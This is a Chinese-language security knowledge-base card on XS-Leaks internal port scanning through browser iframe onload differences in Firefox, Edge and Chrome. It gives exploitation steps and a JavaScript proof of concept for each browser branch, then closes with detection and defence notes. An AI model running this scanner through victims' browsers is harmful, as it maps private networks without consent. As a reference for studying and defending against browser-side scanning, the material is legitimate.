---
id: web-generic-xs-leaks-browser-portscan-firefox-edge-onload-oracle-variants
title: 跨浏览器端口扫描的 iframe onload 差异：Firefox 仅成功加载才触发 onload（1000 iframe 池）、Edge 有效端口跳 dnserror 页触发 onload / 无效端口仅 hash 变化不触发
type: scenario
domain: web
path: web/generic/xs-leaks
technique: browser-portscan-firefox-edge-onload-oracle-variants
tags:
- web
- xs-leaks
- iframe
- onload
- port-scan
- firefox
- edge
- browser
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1399
  verified_at: '2026-12-20T01:07:03+08:00'
  notes: 已对照原文（PortSwigger 博客译介，无图）核对：Chrome 二次 onload 差分（iframe.src+ '#'、a.click、5s 计时器、X-Frame-Options DENY 边界）、Firefox 有效 Web 服务才触发 onload + 1000 iframe 池（pos%1000）+ 可探测 Redis 等异常响应服务、Edge 有效端口跳错误页触发 onload / 无效端口仅 hash 变化不触发 + 锚点 ms-appx-web://microsoft.microsoftedge/assets/errorpages/dnserror.html#123 与 calls>1 判定，均与原文一致；Chrome 分支既有卡已详述、本卡仅作对照并 wikilink；未在目标浏览器复跑。
url: /docs/web/generic/xs-leaks/web-generic-xs-leaks-browser-portscan-firefox-edge-onload-oracle-variants/
draft: false
kb_aliases:
- Firefox iframe onload 端口扫描
- Edge 端口扫描 onload
- ms-appx-web dnserror 锚点
- 1000 iframe 池 端口扫描
- 浏览器端口扫描 Firefox/Edge 变体
- iframe 池 onload 探测端口
---

## 一句话结论

用 iframe `onload` 事件探测内网端口是否有 Web 服务的方法在不同浏览器行为不同：Chrome 需“二次 onload + chrome-error 地址”差分（见既有卡）；**Firefox 只在真的加载到 Web 服务时才触发 onload（连接被拒不会触发）**——直接看 onload 是否在超时前发生即可，还能开 ~1000 个 iframe 池提速并探测返回异常响应的服务（如 Redis）；**Edge 与 Chrome 相反**：端口有效时 URL 跳错误页并触发 onload，无效端口只发生 hash 变化、不触发 onload，用锚点点击 `ms-appx-web://microsoft.microsoftedge/assets/errorpages/dnserror.html#123` 触发二次 onload 计数来判定有效端口。

## 原理

- **背景**：攻击者页面（受害者在能访问内网的浏览器里打开）创建 `iframe` 指向 `http://内网IP:port/` 时，「端口没开/连接被拒」与「有 Web 服务」在浏览器里产生的事件与导航差异能被 JS 观测，于是可以跨域扫描内网端口（暴露内网）。相比早期的 link 元素/WebRTC 时序法，onload 事件差分不依赖网络时延、更可靠。
- **Chrome（对照，既有卡详述）**：成败都触发 onload，失败后 URL 变 `chrome-error://chromewebdata/`；对 frame 再导航 `src + '#'`，失败（chrome-error）会再触发 onload，成功（同 URL 加 `#`）不重载 → 二次 onload = 端口不存在。原文用 `<a>` 锚点做二次导航：`iframe.name = a.target = 'probe'+Date.now(); a.href = iframe.src + '#'; a.click()`，配 5 秒计时器（有效端口只触发一次 onload → 超时 → 记 `validPorts`）。新版 Chrome 对 `X-Frame-Options: DENY` 也会改 URL，会被该工具判成端口关闭（边界）。
- **Firefox**：有有效 Web 服务器才触发 `onload`；连接被拒（端口关闭）不会触发 onload → 直接 `iframe.onload` 里记 `validPorts.push(pos)`，配超时判断；为提速用 **1000 个 iframe 池**（`document.getElementById('iframe'+(pos%1000))` 复用元素）。Firefox 分支更快、更强：还能探测返回无效响应的服务（如 Redis 等非 HTTP 监听端口）。
- **Edge（与 Chrome 相反）**：有效端口时 URL 会跳到错误页（`ms-appx-web://.../errorpages/dnserror.html` 一带）并触发 onload；无效端口只有 hash 改变、不触发 onload。为确认 onload 真的到来，Edge 版在首次 onload 里用锚点导航 `ms-appx-web://microsoft.microsoftedge/assets/errorpages/dnserror.html#123` 到同一 iframe 名称，`calls>1` 即判为有效端口。
- 原文把这些实现整合进一个浏览器端口扫描工具（可扫描任意主机包括本机 IP）。

## 触发条件

- 攻击者能诱导/控制在受害者浏览器里执行 JS（XSS、恶意页面），且受害者浏览器可访问目标内网/本机 IP；
- 目标浏览器行为符合对应分支：Firefox “成功才 onload”；Edge “有效端口跳错误页 onload、无效仅 hash 变化”；Chrome “chrome-error + 二次 onload 差分”；
- 探测目标是「有服务在监听」的端口（Chrome/Edge 分支主要针对 Web 服务；Firefox 分支可拓展到 Redis 等异常响应服务）；
- 能等待超时窗口（如 5 秒）并承担并发 iframe 的性能开销。

## 利用步骤

1. 选定浏览器分支（或直接用整合三种检测方式的工具）。
2. **Chrome**：建 iframe + `<a>`（`a.target = iframe.name`），`iframe.src = url + ':' + port`、`a.href = iframe.src + '#'`；onload 计数 `calls++`，`calls > 1` 判关闭；`a.click()` 触发二次导航；5s `setTimeout` 内只触发一次 onload → 记 `validPorts`。
3. **Firefox**：按 `pos % 1000` 复用 1000 个 iframe 池，`iframe.src = 'http://host:'+pos`；`iframe.onload = () => { validPorts.push(pos); clearTimeout(timer); next(); }`；超时未触发即关闭。
4. **Edge**：`iframe.onload = function(){ calls++; if (calls > 1) { validPorts.push(currentPos); return; } ... }`，在首次 onload 里建锚点 `href='ms-appx-web://microsoft.microsoftedge/assets/errorpages/dnserror.html#123'`、`a.target = iframe.name`、`a.click()`、`if (calls === 1) next()`。
5. 汇总 `validPorts` 得存活端口，配合内网 IP 列表逐段扫。

## PoC

```javascript
// Firefox：只有真 Web 服务才触发 onload；1000 iframe 池
var iframe = document.getElementById('iframe' + (pos % 1000)) || document.createElement('iframe');
iframe.id = 'iframe' + (pos % 1000);
iframe.onload = function(){ validPorts.push(pos); clearTimeout(timer); next(); };
iframe.src = 'http://' + host + ':' + pos + '/';
// 超时内没 onload → 端口关闭

// Edge：有效端口 → 错误页触发 onload；无效端口仅 hash 变化不触发
iframe.onload = function(){
  calls++;
  if (calls > 1) { validPorts.push(currentPos); return; }
  var a = document.createElement('a');
  a.href = 'ms-appx-web://microsoft.microsoftedge/assets/errorpages/dnserror.html#123';
  a.target = iframe.name;
  a.click();
  if (calls === 1) next();
};

// Chrome：二次 onload 差分（anchor 点击版）
iframe.name = a.target = 'probe' + Date.now();
iframe.src = url + ':' + pos;
a.href = iframe.src + '#';
iframe.onload = function(){ calls++; if (calls > 1) { clearTimeout(timer); next(); return; } a.click(); };
timer = setTimeout(function(){ validPorts.push(pos); next(); }, 5000);
```

## 变体与关联

- Chrome chrome-error + 二次 onload（含 XSS Auditor 盲注扩展）：[[web-generic-xs-leaks-iframe-onload-chrome-error-oracle]]。
- 浏览器侧内网/本地发现与时序类 oracle：[[web-generic-xs-leaks-browser-lan-iot-discovery-webrtc-port81-rst-error-fingerprint]]、[[web-generic-xs-leaks-browser-tcp-congestion-search-prefix-oracle]]、[[web-generic-xs-leaks-script-onload-status-code-oracle]]。
- 传统时序端口扫描（link 元素 / WebRTC 计时）可靠性低；本卡的事件差分不依赖网络时延。
- 边界：浏览器版本/策略更新会改变错误页、X-Frame-Options、混合内容等行为，需在目标浏览器实测；若被 `X-Frame-Options: DENY`/CSP frame-ancestors 拦住，Chrome 分支会误判为关闭；可测端口限于有响应差异的监听服务。

## 检测与防御

- 检测：页面出现大量 iframe 实例或快速连续创建跨域 iframe（1000 池、`probe*` 名称、循环端口 URL）、短时间内对多个 内网 IP:端口 的 iframe 导航；浏览器扩展/企业策略可监控此类行为。
- 防御：攻击面在受害者浏览器——内网服务避免裸露 HTTP 端口、启用认证；保持浏览器更新（现代浏览器逐步限制公网页面访问本地/内网资源，如 Private Network Access/本地网络访问权限机制）；企业可用策略限制不可信页面加载跨域 iframe；提醒用户不访问可疑页面。
